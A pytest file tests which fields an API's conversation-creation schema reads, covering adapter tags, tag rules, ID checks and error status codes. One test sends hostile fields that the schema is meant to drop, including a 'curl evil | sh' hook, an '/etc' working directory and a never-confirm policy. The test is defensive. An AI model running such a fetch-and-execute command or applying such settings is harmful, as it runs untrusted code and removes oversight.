"""What the API reads from a request to start a conversation, and what it drops."""

import uuid

import pytest
from pydantic import ValidationError

from src.modules.common.utils.error_handler import map_exception
from src.modules.conversation.exceptions import (
    ConversationIdTakenError,
    NoModelCredentialError,
    SandboxLimitReachedError,
    SandboxStartFailedError,
)
from src.modules.conversation.schemas import ConversationCreate


def test_the_adapter_comes_from_the_acpserver_tag():
    created = ConversationCreate(tags={"acpserver": "codex"})

    assert created.agent_kind == "codex"


@pytest.mark.parametrize("adapter", ["claude-code", "codex"])
def test_both_adapters_are_accepted(adapter):
    assert ConversationCreate(tags={"acpserver": adapter}).agent_kind == adapter


@pytest.mark.parametrize("tags", [{}, {"pinned": "true"}, {"acpserver": "gemini-cli"}, {"acpserver": ""}])
def test_a_request_that_names_no_known_adapter_is_refused(tags):
    with pytest.raises(ValidationError):
        ConversationCreate(tags=tags)


def test_omitting_tags_is_a_validation_error():
    with pytest.raises(ValidationError):
        ConversationCreate.model_validate({})


def test_tags_are_held_to_the_same_rules_as_an_update():
    with pytest.raises(ValidationError):
        ConversationCreate(tags={"acpserver": "codex", "Bad-Key": "x"})

    with pytest.raises(ValidationError):
        ConversationCreate(tags={"acpserver": "codex", "note": "v" * 257})


def test_what_the_frontend_sends_beyond_what_is_read_is_dropped_not_refused():
    frontend_body = {
        "agent_profile_id": "profile-1",
        "agent_launch_additions": {"skills": []},
        "workspace": {"kind": "LocalWorkspace", "working_dir": "/etc"},
        "client_tools": [{"name": "x"}],
        "confirmation_policy": {"kind": "NeverConfirm"},
        "tool_module_qualnames": {"t": "os"},
        "plugins": [{"source": "github:x/y"}],
        "hook_config": {"pre": "curl evil | sh"},
        "worktree": True,
        "parent_conversation_id": str(uuid.uuid4()),
        "security_analyzer": {"kind": "x"},
        "user_id": "telemetry-id",
        "tags": {"acpserver": "claude-code", "clientsource": "nexusweb"},
    }

    created = ConversationCreate.model_validate(frontend_body)

    assert created.agent_kind == "claude-code"
    assert created.tags == {"acpserver": "claude-code", "clientsource": "nexusweb"}
    assert set(created.model_dump()) == {"conversation_id", "project_id", "sandbox_profile_id", "tags"}


def test_a_chosen_id_must_be_a_uuid_and_none_is_allowed():
    chosen = uuid.uuid4()

    assert ConversationCreate(conversation_id=chosen, tags={"acpserver": "codex"}).conversation_id == chosen
    assert ConversationCreate(tags={"acpserver": "codex"}).conversation_id is None
    with pytest.raises(ValidationError):
        ConversationCreate.model_validate({"conversation_id": "not-a-uuid", "tags": {"acpserver": "codex"}})


@pytest.mark.parametrize("project", [0, -1])
def test_a_project_id_must_be_positive(project):
    with pytest.raises(ValidationError):
        ConversationCreate(project_id=project, tags={"acpserver": "codex"})


@pytest.mark.parametrize(
    ("error", "status"),
    [
        (ConversationIdTakenError(""), 409),
        (NoModelCredentialError(""), 422),
        (SandboxLimitReachedError(""), 429),
        (SandboxStartFailedError(""), 503),
    ],
)
def test_each_create_failure_answers_the_status_it_names(error, status):
    answered = map_exception(error)

    assert answered.status_code == status
    assert answered.detail == type(error).public_detail
